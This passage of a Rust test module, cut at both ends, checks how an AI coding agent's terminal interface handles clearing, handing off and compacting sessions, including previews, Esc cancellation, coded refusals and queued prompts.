        ask_clear(old_id, name, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::New { name: None }],
            "an idle conversation is left at once"
        );
    }

    /// A clear while a turn runs stops the turn, and asks for the new conversation only once the
    /// turn's ending has arrived.
    #[test]
    fn a_clear_during_a_turn_waits_for_its_ending_before_it_starts_the_new_conversation() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.busy = true;
        ask_clear(String::from("s-old"), None, &mut source, &mut view);
        assert!(view.clearing.is_some(), "the clear is waiting");
        assert!(view.status.contains("stopping"), "{}", view.status);
        finish_clear(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::Interrupt],
            "the turn is asked to stop, and no new conversation is asked for while it runs"
        );
        apply(
            Frame::Done {
                answer: String::new(),
                reason: TurnEnd::Interrupted,
            },
            &mut view,
        );
        assert!(!view.busy, "the ending closed the turn");
        finish_clear(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::Interrupt, Request::New { name: None }],
            "the new conversation is asked for after the ending"
        );
        assert!(view.clearing.is_none());
    }

    /// `Esc` while a draft runs asks the agent to stop it; once the refusal that answers the stop
    /// has arrived, `Esc` on an empty composer quits as it always did.
    #[test]
    fn escape_while_a_draft_runs_stops_it_and_quits_only_once_it_has_answered() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        start_compact(&mut source, &mut view);
        let outcome = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(
            matches!(outcome, Outcome::Interrupt),
            "escape asks the running draft to stop"
        );
        apply(
            Frame::Refused {
                message: String::from("the summary request was interrupted; nothing was compacted"),
                code: Some(String::from("compact_unavailable")),
            },
            &mut view,
        );
        assert!(!view.drafting, "the refusal ends the wait");
        let outcome = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(
            matches!(outcome, Outcome::Quit),
            "with nothing running, escape on an empty composer quits as it always did"
        );
    }

    /// `Esc` during that wait abandons the clear: the conversation stays attached and nothing is
    /// created, even when the turn then ends.
    #[test]
    fn escape_during_a_clear_wait_abandons_it_and_creates_nothing() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.busy = true;
        ask_clear(String::from("s-old"), None, &mut source, &mut view);
        let outcome = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(
            matches!(outcome, Outcome::Continue),
            "escape abandons the clear rather than asking the turn to stop again"
        );
        assert!(view.clearing.is_none());
        assert!(view.status.contains("abandoned"), "{}", view.status);
        apply(
            Frame::Done {
                answer: String::new(),
                reason: TurnEnd::Interrupted,
            },
            &mut view,
        );
        finish_clear(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::Interrupt],
            "the turn was asked to stop, and the abandoned clear never asks for a new conversation"
        );
    }

    /// The attachment a clear asked for replaces the transcript with the new conversation's,
    /// following its stream, and names the one it left behind.
    #[test]
    fn the_attachment_after_a_clear_shows_the_new_conversation_and_names_the_old() {
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("s-old"));
        view.transcript
            .push(Entry::prose(Role::User, "an old question"));
        let mut source = Scripted::new(Vec::new());
        begin_new_conversation(
            crate::maintenance::Switch::Clear {
                old_id: String::from("s-old"),
                name: None,
            },
            &mut source,
            &mut view,
        );
        apply(
            Frame::Attached {
                session: session_info("s-new"),
                stream: mark("p2-h1", 0, 0),
            },
            &mut view,
        );
        let shown = shown(&view);
        assert!(
            !shown.iter().any(|text| text.contains("old question")),
            "{shown:?}"
        );
        assert!(
            shown
                .iter()
                .any(|text| text.contains("s-old") && text.contains("stopped and kept")),
            "the old conversation is named: {shown:?}"
        );
        assert!(
            view.stream.is_own("p2-h1"),
            "the stream follows the new session"
        );
        assert_eq!(view.attached_id.as_deref(), Some("s-new"));
        assert!(
            view.switch.is_none(),
            "the clear is complete at its attachment"
        );
    }

    /// A recorded transcript's `/clear` stays the screen erasure it always was, and `/clear now`
    /// still parses as the clear.
    #[test]
    fn a_recorded_clear_stays_on_the_screen_and_clear_now_still_parses() {
        assert_eq!(
            route_submission(String::from("/clear"), false),
            Routed::Clear
        );
        assert_eq!(
            route_submission(String::from("/clear now"), true),
            Routed::ClearSession
        );
    }

    /// A handoff drafts on `/handoff`, previews what the agent wrote, and `y` commits that draft by
    /// its id, with the name asked for carried through.
    #[test]
    fn a_handoff_draft_is_previewed_and_y_commits_it_by_its_id() {
        assert_eq!(
            route_submission(String::from("/handoff"), true),
            Routed::Handoff(None)
        );
        assert_eq!(
            route_submission(String::from("/handoff notes"), true),
            Routed::Handoff(Some(String::from("notes")))
        );
        assert!(
            matches!(
                route_submission(String::from("/handoff two words"), true),
                Routed::Say(text) if text.contains("one word")
            ),
            "more than one word is refused, not cut to the first"
        );
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        start_handoff(Some(String::from("notes")), &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::HandoffDraft {
                name: Some(String::from("notes"))
            }]
        );
        apply(
            Frame::HandoffDraft {
                draft_id: String::from("d1"),
                text: String::from("source_session: s\n\nthe narrative"),
            },
            &mut view,
        );
        assert!(
            matches!(
                &view.preview,
                Some(crate::maintenance::Preview::Handoff { draft_id, name, .. })
                    if draft_id == "d1" && name.as_deref() == Some("notes")
            ),
            "the preview opens on the draft: {:?}",
            view.preview
        );
        assert!(
            !shown(&view)
                .iter()
                .any(|text| text.contains("notes") && text.contains("source")),
            "the draft is not sent as the reader's own words"
        );
        pause(&mut view);
        let outcome = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        let Outcome::CommitHandoff { draft_id, name } = outcome else {
            panic!("y commits the draft")
        };
        assert_eq!(draft_id, "d1");
        commit_handoff(&draft_id, name, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().last(),
            Some(&Request::HandoffCommit {
                draft_id: String::from("d1")
            })
        );
    }

    /// `Esc` on a handoff preview drops the draft and sends nothing: the only request the agent
    /// ever saw is the draft it was asked for, and a key after the preview has gone commits
    /// nothing.
    #[test]
    fn escape_on_a_handoff_preview_sends_nothing() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        start_handoff(None, &mut source, &mut view);
        apply(
            Frame::HandoffDraft {
                draft_id: String::from("d1"),
                text: String::from("text"),
            },
            &mut view,
        );
        pause(&mut view);
        let outcome = handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        assert!(matches!(outcome, Outcome::Continue));
        session_outcome(outcome, &mut source, &mut view);
        assert!(view.preview.is_none());
        let after = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        assert!(
            !matches!(
                after,
                Outcome::CommitHandoff { .. } | Outcome::CommitCompact(_)
            ),
            "with the preview gone, y commits nothing"
        );
        session_outcome(after, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::HandoffDraft { name: None }],
            "no commit and no session was asked for"
        );
        assert!(view.switch.is_none(), "no switch is pending");
    }

    /// The seed of a handoff is drawn as generated data, not as the reader's words, and the
    /// session's history begins with it.
    #[test]
    fn a_seed_is_drawn_as_generated_data_and_never_as_the_readers_message() {
        let mut view = attached_view("e1", 0);
        let mut source = Scripted::new(Vec::new());
        view.switch = Some(crate::maintenance::Switch::Handoff { name: None });
        apply(
            Frame::Attached {
                session: session_info("s-new"),
                stream: mark("p2-h1", 0, 0),
            },
            &mut view,
        );
        apply(
            Frame::Seeded {
                text: String::from("## Goal\n- ship the parser"),
                source_session_id: String::from("s-old"),
                source_event_count: 4,
                name: None,
                back_link_recorded: true,
            },
            &mut view,
        );
        let seed = view
            .transcript
            .entries()
            .iter()
            .find(|entry| matches!(entry.kind(), EntryKind::Seed { .. }))
            .expect("the seed is drawn");
        assert_eq!(seed.role(), Role::Harness);
        assert!(seed.text().contains("ship the parser"));
        assert!(
            !view
                .transcript
                .entries()
                .iter()
                .any(|entry| entry.role() == Role::User),
            "no entry is the reader's own words"
        );
        let _ = &mut source;
    }

    /// Counts the seed blocks a transcript draws.
    fn seed_blocks(view: &ViewState) -> usize {
        view.transcript
            .entries()
            .iter()
            .filter(|entry| matches!(entry.kind(), EntryKind::Seed { .. }))
            .count()
    }

    /// The `Seeded` frame the agent sends on an attachment to a session `s-old` handed off to.
    fn seeded_frame() -> Frame {
        Frame::Seeded {
            text: String::from("## Goal\n- ship the parser"),
            source_session_id: String::from("s-old"),
            source_event_count: 2,
            name: None,
            back_link_recorded: true,
        }
    }

    /// Resuming a seeded session draws its seed once: the replayed log already holds it, and the
    /// `Seeded` frame of the live attachment adds no second block.
    #[test]
    fn a_live_attach_to_a_seeded_session_draws_its_seed_once() {
        use nanus_domain::context::managed::{ContextFrontier, Digest, HandoffSeed};
        let mut session = Session::new(SessionId::new("s-new"), 0, "/w");
        session.upgrade_to_managed_body();
        session.append(nanus_domain::SessionEvent::ContextSeed {
            payload: Box::new(HandoffSeed {
                text: String::from("## Goal\n- ship the parser"),
                document_blake3: Digest::of(b"## Goal\n- ship the parser"),
                source_session_id: String::from("s-old"),
                source_frontier: ContextFrontier {
                    session_id: String::from("s-old"),
                    event_count: 2,
                    prefix_blake3: Digest::of(b"prefix"),
                    projection_revision: 0,
                },
            }),
        });
        let mut view = attached_view("e1", 0);
        view.transcript = crate::replay::transcript_of(&session);
        assert_eq!(seed_blocks(&view), 1, "the replay draws the seed");
        apply(seeded_frame(), &mut view);
        assert_eq!(
            seed_blocks(&view),
            1,
            "the live frame does not draw it again"
        );
    }

    /// After a handoff's attachment the transcript starts empty, so the `Seeded` frame draws it.
    #[test]
    fn the_attachment_a_handoff_makes_draws_its_seed_once() {
        let mut view = attached_view("e1", 0);
        view.transcript
            .push(Entry::prose(Role::User, "old question"));
        view.switch = Some(crate::maintenance::Switch::Handoff { name: None });
        apply(
            Frame::Attached {
                session: session_info("s-new"),
                stream: mark("p2-h1", 0, 0),
            },
            &mut view,
        );
        assert_eq!(seed_blocks(&view), 0);
        apply(seeded_frame(), &mut view);
        assert_eq!(seed_blocks(&view), 1);
    }

    /// `/context managed` on a compacted session is refused by the agent with `compacted_session`:
    /// the refusal is shown with its code beside the bare sentence, and the mode does not move.
    #[test]
    fn a_compacted_session_refuses_managed_context_and_the_interface_changes_nothing() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        request_context(ContextAction::Managed, &mut source, &mut view);
        assert!(
            view.context_change_asked.is_some(),
            "the change was asked for"
        );
        apply(
            Frame::Refused {
                message: String::from(
                    "this session was compacted; managed context needs a new session",
                ),
                code: Some(String::from("compacted_session")),
            },
            &mut view,
        );
        assert_eq!(
            view.context_mode,
            nanus_domain::context::managed::ContextMode::Legacy,
            "the mode stays legacy"
        );
        assert!(
            view.context_change_asked.is_none(),
            "nothing is waiting any more"
        );
        let shown = shown(&view);
        let line = shown
            .iter()
            .find(|text| text.contains("compacted"))
            .expect("the refusal is shown");
        assert!(line.ends_with("(compacted_session)"), "{line}");
        assert_eq!(
            line.matches("compacted_session").count(),
            1,
            "the code once: {line}"
        );
        // Nothing is left waiting on the refused change: the next context request is sent rather
        // than held behind an acknowledgement that will never come.
        request_context(ContextAction::Status, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[
                Request::Context {
                    action: ContextAction::Managed
                },
                Request::Context {
                    action: ContextAction::Status
                },
            ],
        );
    }

    /// The agent answers a handoff or compaction asked for with no session attached with a coded
    /// refusal; the interface shows it as one, and a refused commit leaves no switch pending.
    #[test]
    fn an_unattached_maintenance_refusal_is_shown_with_its_code_and_clears_the_switch() {
        let mut view = attached_view("e1", 0);
        view.switch = Some(crate::maintenance::Switch::Handoff { name: None });
        for code in ["handoff_unavailable", "compact_unavailable"] {
            apply(
                Frame::Refused {
                    message: String::from("this connection is not attached to a session"),
                    code: Some(code.to_owned()),
                },
                &mut view,
            );
            assert!(
                shown(&view)
                    .iter()
                    .any(|text| text.ends_with(&format!("({code})"))),
                "{code}"
            );
        }
        assert!(
            view.switch.is_none(),
            "no attachment is coming for a refused handoff"
        );
        let mut clearing = attached_view("e1", 0);
        clearing.switch = Some(crate::maintenance::Switch::Clear {
            old_id: String::from("s-old"),
            name: None,
        });
        apply(
            Frame::Refused {
                message: String::from("unrelated"),
                code: None,
            },
            &mut clearing,
        );
        assert!(
            clearing.switch.is_some(),
            "a clear's switch is not a handoff's"
        );
    }

    /// A seed whose back-link was not written says so, and a seed named differently from the name
    /// asked for says the session was created but not named.
    #[test]
    fn a_seed_reports_a_missing_back_link_and_a_name_that_did_not_stick() {
        let mut view = attached_view("e1", 0);
        view.switch = Some(crate::maintenance::Switch::Handoff {
            name: Some(String::from("later")),
        });
        apply(
            Frame::Seeded {
                text: String::from("doc"),
                source_session_id: String::from("s-old"),
                source_event_count: 4,
                name: None,
                back_link_recorded: false,
            },
            &mut view,
        );
        let shown = shown(&view);
        assert!(
            shown
                .iter()
                .any(|text| text.contains("does not record the handoff")),
            "{shown:?}"
        );
        assert!(
            shown
                .iter()
                .any(|text| text.contains("created but not named") && text.contains("later")),
            "{shown:?}"
        );
        assert!(view.switch.is_none(), "the handoff is complete");
    }

    /// A name that did stick draws no naming notice, and a back-link that was written draws none
    /// either.
    #[test]
    fn a_seed_that_names_what_was_asked_and_links_back_draws_no_notice() {
        let mut view = attached_view("e1", 0);
        view.switch = Some(crate::maintenance::Switch::Handoff {
            name: Some(String::from("later")),
        });
        apply(
            Frame::Seeded {
                text: String::from("doc"),
                source_session_id: String::from("s-old"),
                source_event_count: 4,
                name: Some(String::from("later")),
                back_link_recorded: true,
            },
            &mut view,
        );
        let shown = shown(&view);
        assert!(
            !shown
                .iter()
                .any(|text| text.contains("created but not named")
                    || text.contains("does not record")),
            "{shown:?}"
        );
    }

    /// A handoff is a managed-session action: a recording refuses it with a sentence.
    #[test]
    fn a_handoff_or_compaction_on_a_recording_is_refused_with_a_sentence() {
        for command in ["/handoff", "/compact"] {
            let Routed::Say(message) = route_submission(String::from(command), false) else {
                panic!("{command} is refused on a recording")
            };
            assert!(message.contains("recording"), "{message}");
        }
    }

    /// A compaction draft is previewed; `y` commits it and `Esc` sends nothing.
    #[test]
    fn a_compaction_draft_is_previewed_and_y_commits_it() {
        assert_eq!(
            route_submission(String::from("/compact"), true),
            Routed::Compact
        );
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        start_compact(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::CompactDraft]
        );
        apply(
            Frame::CompactDraft {
                draft_id: String::from("d2"),
                text: String::from("the summary"),
                dropped_turns: 0,
                usage: None,
                boundary_event_count: 8,
            },
            &mut view,
        );
        pause(&mut view);
        let outcome = handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view);
        let Outcome::CommitCompact(draft_id) = outcome else {
            panic!("y commits the compaction")
        };
        assert_eq!(draft_id, "d2");
        commit_compact(&draft_id, &mut source, &mut view);
        assert_eq!(
            source.requests.borrow().last(),
            Some(&Request::CompactCommit {
                draft_id: String::from("d2")
            })
        );
    }

    /// The compaction preview says what was left out only when something was.
    #[test]
    fn the_compaction_preview_names_dropped_turns_only_when_there_are_some() {
        let mut view = attached_view("e1", 0);
        apply(
            Frame::CompactDraft {
                draft_id: String::from("d2"),
                text: String::from("the summary"),
                dropped_turns: 0,
                usage: None,
                boundary_event_count: 8,
            },
            &mut view,
        );
        let whole = view.dialog_text().expect("the preview is open");
        assert!(!whole.contains("older turn"), "{whole}");
        assert!(whole.contains("the summary"), "{whole}");
        assert!(whole.contains("The cut is at event 8"), "{whole}");
        assert!(
            whole.contains("no way to read"),
            "the warning is shown: {whole}"
        );

        apply(
            Frame::CompactDraft {
                draft_id: String::from("d3"),
                text: String::from("the summary"),
                dropped_turns: 2,
                usage: Some(nanus_link::protocol::DraftUsage {
                    prompt_tokens: 100,
                    completion_tokens: 9,
                    reasoning_tokens: 0,
                    cache_hit_tokens: 40,
                    cache_miss_tokens: 60,
                }),
                boundary_event_count: 0,
            },
            &mut view,
        );
        let partial = view.dialog_text().expect("the preview is open");
        assert!(partial.contains("2 older turns did not fit"), "{partial}");
        assert!(partial.contains("100 prompt"), "{partial}");
        assert!(
            partial.contains("did not say which event"),
            "an absent count is unknown: {partial}"
        );
    }

    /// `Esc` on a compaction preview sends nothing, and a stale refusal is shown with its code.
    #[test]
    fn a_compaction_cut_draws_a_divider_and_a_stale_refusal_shows_its_code() {
        let mut view = attached_view("e1", 0);
        view.transcript
            .push(Entry::prose(Role::User, "first question"));
        apply(
            Frame::Compacted {
                boundary_event_count: 4,
                summary: String::from("the summary"),
            },
            &mut view,
        );
        let entries = view.transcript.entries();
        assert!(
            matches!(entries[0].kind(), EntryKind::Text),
            "above the cut stays"
        );
        assert!(
            matches!(entries[1].kind(), EntryKind::Cut { boundary: 4 }),
            "the divider is at the cut: {:?}",
            entries[1].kind()
        );
        assert_eq!(entries[1].text(), "the summary");

        apply(
            Frame::Refused {
                message: String::from("the session changed after this summary was drafted"),
                code: Some(String::from("stale_draft")),
            },
            &mut view,
        );
        let last = view
            .transcript
            .entries()
            .last()
            .expect("a notice")
            .text()
            .to_owned();
        assert!(
            last.contains("changed after") && last.contains("stale_draft"),
            "{last}"
        );
        apply(
            Frame::Refused {
                message: String::from("no model is selected"),
                code: None,
            },
            &mut view,
        );
        let last = view
            .transcript
            .entries()
            .last()
            .expect("a notice")
            .text()
            .to_owned();
        assert_eq!(last, "no model is selected", "no code, no parenthesis");
    }

    /// A replayed transcript draws the cut, the seed and the handoff's new session as they were.
    #[test]
    fn a_replayed_session_draws_the_divider_the_seed_and_the_handoff() {
        use nanus_domain::context::managed::{ContextFrontier, Digest, HandoffRecord, HandoffSeed};
        let frontier = ContextFrontier {
            session_id: String::from("s-old"),
            event_count: 2,
            prefix_blake3: Digest::of(b"prefix"),
            projection_revision: 0,
        };
        let mut session = Session::new(SessionId::new("s-new"), 0, "/w");
        session.upgrade_to_managed_body();
        session.append(nanus_domain::SessionEvent::ContextSeed {
            payload: Box::new(HandoffSeed {
                text: String::from("## Goal\n- ship the parser"),
                document_blake3: Digest::of(b"## Goal\n- ship the parser"),
                source_session_id: String::from("s-old"),
                source_frontier: frontier.clone(),
            }),
        });
        session.append(nanus_domain::SessionEvent::ContextHandoff {
            payload: Box::new(HandoffRecord {
                source_frontier: frontier,
                new_session_id: String::from("s-newer"),
                document_blake3: Digest::of(b"doc"),
                confirmed: true,
            }),
        });
        let transcript = crate::replay::transcript_of(&session);
        let kinds: Vec<&EntryKind> = transcript.entries().iter().map(Entry::kind).collect();
        assert!(
            kinds
                .iter()
                .any(|kind| matches!(kind, EntryKind::Seed { source } if source == "s-old")),
            "the seed is replayed: {kinds:?}"
        );
        assert!(
            transcript
                .entries()
                .iter()
                .any(|entry| entry.text().contains("handed off to session s-newer")),
            "the handoff names the new session"
        );
    }

    /// A source over `store` that is attached to `id`, with no connection behind it.
    fn detached_remote(store: &StoreHandle, id: &str) -> Remote {
        let (requests, pending) = mpsc::unbounded_channel();
        Remote {
            session: Session::new(SessionId::new(id), 0, "/w"),
            label: short_id(id),
            name: None,
            store: std::rc::Rc::clone(store),
            client: None,
            requests,
            pending: Some(pending),
            approval: None,
            workspace: String::from("/w"),
            model: None,
            models: Vec::new(),
            allow_custom_models: false,
            configured_models: None,
            model_efforts: Vec::new(),
            provider: None,
            plan: None,
            providers: Vec::new(),
            effort: None,
            busy: false,
            stream: mark("e1", 0, 0),
            notice: None,
        }
    }

    /// A stored session with one prompt in it, so reading it back shows it has events.
    fn save_with_prompt(store: &StoreHandle, id: &str, prompt: &str) {
        let mut session = Session::new(SessionId::new(id), 0, "/w");
        session.append(nanus_domain::SessionEvent::UserMessage {
            text: prompt.to_owned(),
            content_blocks: None,
        });
        nanus_kernel::runtime::block_on(store.save(&session)).expect("the session is saved");
    }

    /// The clear warning quotes a name only when the session holds one: an unnamed session's short
    /// id is its label in the title bar, never a name it can be resumed by.
    #[test]
    fn the_clear_warning_names_a_session_only_when_it_has_a_name() {
        let dir = tempfile::tempdir().expect("temp dir");
        let store = nanus_kernel::runtime::block_on(async {
            JsonlStore::new(dir.path().to_path_buf())
                .await
                .expect("the store opens")
                .handle()
        });
        let mut source = detached_remote(&store, "01a09558-old");
        assert!(
            source.label().is_some(),
            "an unnamed session still has a label"
        );
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("01a09558-old"));
        open_clear_dialog(&source, &mut view);
        let dialog = view.clear_dialog.clone().expect("the warning is open");
        assert_eq!(dialog.name, None);
        assert!(
            !crate::maintenance::clear_warning(&dialog).contains("named"),
            "{dialog:?}"
        );
        source.name = Some(String::from("notes"));
        open_clear_dialog(&source, &mut view);
        let named = view.clear_dialog.clone().expect("the warning is open");
        assert_eq!(named.name.as_deref(), Some("notes"));
        assert!(crate::maintenance::clear_warning(&named).contains("named \"notes\""));
    }

    /// After a clear and after a handoff, the session the exit summary reads is the one the
    /// connection is in now: the attachment the agent made is what the source follows.
    #[test]
    fn after_a_clear_or_a_handoff_the_exit_summary_reads_the_session_the_connection_is_in() {
        let dir = tempfile::tempdir().expect("temp dir");
        let store = nanus_kernel::runtime::block_on(async {
            JsonlStore::new(dir.path().to_path_buf())
                .await
                .expect("the store opens")
                .handle()
        });
        save_with_prompt(&store, "s-old", "the old question");
        save_with_prompt(&store, "s-clear", "the cleared conversation");
        save_with_prompt(&store, "s-handoff", "the handed-off conversation");
        let mut source = detached_remote(&store, "s-old");

        follow_attachment(
            &mut source,
            &Frame::Attached {
                session: session_info("s-clear"),
                stream: mark("e2", 0, 0),
            },
        );
        source.refresh();
        assert_eq!(source.session().id().as_str(), "s-clear", "after a clear");
        assert_eq!(source.session().event_count(), 1, "its own log is read");

        follow_attachment(
            &mut source,
            &Frame::Attached {
                session: session_info("s-handoff"),
                stream: mark("e3", 0, 0),
            },
        );
        source.refresh();
        assert_eq!(
            source.session().id().as_str(),
            "s-handoff",
            "after a handoff"
        );
        assert_eq!(source.session().event_count(), 1);
    }

    /// A connection that never switched still summarises the session it opened, and a new
    /// conversation with no record yet is shown empty rather than as the one it left.
    #[test]
    fn a_connection_that_never_switched_summarises_its_own_session() {
        let dir = tempfile::tempdir().expect("temp dir");
        let store = nanus_kernel::runtime::block_on(async {
            JsonlStore::new(dir.path().to_path_buf())
                .await
                .expect("the store opens")
                .handle()
        });
        save_with_prompt(&store, "s-old", "the old question");
        let mut source = detached_remote(&store, "s-old");
        source.refresh();
        assert_eq!(
            source.session().id().as_str(),
            "s-old",
            "no attachment, no change"
        );
        assert_eq!(source.session().event_count(), 1);

        follow_attachment(
            &mut source,
            &Frame::Attached {
                session: session_info("s-unsaved"),
                stream: mark("e4", 0, 0),
            },
        );
        source.refresh();
        assert_eq!(source.session().id().as_str(), "s-unsaved");
        assert_eq!(
            source.session().event_count(),
            0,
            "a conversation nothing was written to is empty, not the old one"
        );
    }

    /// The view a clear or a handoff leaves: a session with a name, tokens spent, a managed mode
    /// and a goal on screen, all of which belong to the conversation being left.
    fn view_of_an_old_session() -> ViewState {
        let mut view = attached_view("e1", 0);
        view.attached_id = Some(String::from("s-old"));
        view.label = Some(String::from("old-name"));
        view.tokens_used = 500;
        view.context_mode = nanus_domain::context::managed::ContextMode::Managed;
        view.goal_shown = Some(String::from("goal: the old one"));
        view.context_shown = Some(String::from("managed/1"));
        view.decisions_shown.insert(String::from("d:1"));
        view
    }

    /// After a clear's attachment the title, the token count, the goal and decisions drawn and the
    /// mode are the new session's, the source follows it, and the agent is asked for its status.
    #[test]
    fn a_clear_attachment_forgets_the_old_sessions_title_tokens_and_mode() {
        let mut source = Scripted::new(Vec::new());
        let mut view = view_of_an_old_session();
        ask_clear(String::from("s-old"), None, &mut source, &mut view);
        receive(
            Frame::Attached {
                session: session_info("0123456789-new"),
                stream: mark("p2-h1", 0, 0),
            },
            &mut source,
            &mut view,
        );
        assert_eq!(
            view.label.as_deref(),
            Some("01234567"),
            "an unnamed session's short id"
        );
        assert_eq!(view.tokens_used, 0);
        assert_eq!(
            view.context_mode,
            nanus_domain::context::managed::ContextMode::Legacy,
            "a new session is legacy until the agent says otherwise"
        );
        assert_eq!(view.goal_shown, None);
        assert_eq!(view.context_shown, None);
        assert!(view.decisions_shown.is_empty());
        assert_eq!(source.followed, vec![String::from("0123456789-new")]);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[
                Request::New { name: None },
                Request::Context {
                    action: ContextAction::Status
                },
            ],
            "the new session's context is the agent's answer"
        );
    }

    /// After a handoff's attachment the session is managed and titled by its name, and no status
    /// is asked for, because a seeded session is managed by construction.
    #[test]
    fn a_handoff_attachment_is_managed_and_titled_by_the_new_sessions_name() {
        let mut source = Scripted::new(Vec::new());
        let mut view = view_of_an_old_session();
        view.context_mode = nanus_domain::context::managed::ContextMode::Legacy;
        commit_handoff("d1", Some(String::from("notes")), &mut source, &mut view);
        let mut session = session_info("s-new");
        session.name = Some(String::from("notes"));
        receive(
            Frame::Attached {
                session,
                stream: mark("p2-h1", 0, 0),
            },
            &mut source,
            &mut view,
        );
        assert_eq!(view.label.as_deref(), Some("notes"));
        assert_eq!(view.tokens_used, 0);
        assert_eq!(
            view.context_mode,
            nanus_domain::context::managed::ContextMode::Managed
        );
        assert_eq!(source.followed, vec![String::from("s-new")]);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::HandoffCommit {
                draft_id: String::from("d1")
            }]
        );
    }

    /// An attachment the interface did not ask for changes neither what the screen shows nor what
    /// the source reports, so the two never describe different conversations.
    #[test]
    fn a_stray_attachment_changes_neither_the_view_nor_the_source() {
        let mut source = Scripted::new(Vec::new());
        let mut view = view_of_an_old_session();
        receive(
            Frame::Attached {
                session: session_info("s-other"),
                stream: mark("p9-h1", 0, 0),
            },
            &mut source,
            &mut view,
        );
        assert_eq!(view.label.as_deref(), Some("old-name"));
        assert_eq!(view.tokens_used, 500);
        assert_eq!(view.attached_id.as_deref(), Some("s-old"));
        assert!(source.followed.is_empty(), "the source is not moved");
        assert!(source.requests.borrow().is_empty());
    }

    /// A prompt typed while a draft runs waits for it, because the draft holds the session; once
    /// the draft is answered and its preview gone, the prompt is sent.
    #[test]
    fn a_prompt_typed_while_a_draft_runs_waits_until_the_draft_is_over() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        start_compact(&mut source, &mut view);
        send_or_queue(String::from("next question"), &mut source, &mut view);
        flush_queue(&mut source, &mut view);
        assert!(view.has_queued(), "held while the draft runs");
        apply(
            Frame::CompactDraft {
                draft_id: String::from("d1"),
                text: String::from("the summary"),
                dropped_turns: 0,
                usage: None,
                boundary_event_count: 4,
            },
            &mut view,
        );
        flush_queue(&mut source, &mut view);
        assert!(view.has_queued(), "held while the preview is open");
        handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view);
        flush_queue(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[
                Request::CompactDraft,
                Request::Prompt {
                    text: String::from("next question")
                },
            ],
            "sent once the preview was cancelled"
        );
    }

    /// A prompt typed while a clear waits for its attachment is held, not sent into whichever
    /// session the agent puts the connection in, and is sent once the new conversation is there.
    #[test]
    fn a_prompt_typed_while_a_switch_is_pending_is_sent_after_the_attachment() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        ask_clear(String::from("s-old"), None, &mut source, &mut view);
        send_or_queue(String::from("for the new one"), &mut source, &mut view);
        flush_queue(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().as_slice(),
            &[Request::New { name: None }]
        );
        receive(
            Frame::Attached {
                session: session_info("s-new"),
                stream: mark("p2-h1", 0, 0),
            },
            &mut source,
            &mut view,
        );
        flush_queue(&mut source, &mut view);
        assert_eq!(
            source.requests.borrow().last(),
            Some(&Request::Prompt {
                text: String::from("for the new one")
            })
        );
        assert!(
            shown(&view).iter().any(|text| text == "for the new one"),
            "drawn in the new conversation"
        );
    }

    /// A committed handoff clears as a clear does: the prompts queued for the conversation being
    /// left are discarded, and the reader is told how many.
    #[test]
    fn a_committed_handoff_discards_the_prompts_queued_for_the_old_conversation() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        view.enqueue(String::from("for the old one"));
        commit_handoff("d1", None, &mut source, &mut view);
        assert!(!view.has_queued());
        assert!(
            shown(&view)
                .iter()
                .any(|text| text.contains("1 queued prompt for the conversation being left")),
            "{:?}",
            shown(&view)
        );
        let mut kept = attached_view("e1", 0);
        kept.enqueue(String::from("still wanted"));
        start_handoff(None, &mut source, &mut kept);
        assert!(kept.has_queued(), "a draft alone discards nothing");
    }

    /// An agent that cannot open the new conversation answers `New` with a failure, and the
    /// connection then follows nothing: the interface is told to end, with the agent's reason and
    /// how to get back to the conversation it left.
    #[test]
    fn a_failed_new_conversation_ends_the_interface_with_the_reason_and_the_way_back() {
        let mut source = Scripted::new(Vec::new());
        let mut view = attached_view("e1", 0);
        ask_clear(String::from("s-old"), None, &mut source, &mut view);
        apply(
            Frame::Failed {
                message: String::from("the store could not open a session"),
            },
            &mut view,
        );
        assert!(view.switch.is_none(), "the switch is over");
        let ended = view.ended.clone().unwrap_or_default();
        assert!(
            ended.contains("the store could not open a session")
                && ended.contains("no longer follows s-old")
                && ended.contains("--resume s-old"),
            "the interface ends with the agent's reason and the way back: {ended:?}"
        );
        assert!(
            !ended.contains("stays attached"),
            "nothing claims the old conversation is still attached"
        );
    }

    /// A handoff whose new session could not be attached ends the interface too, and points at
    /// the listing where the created session can be found.
    #[test]
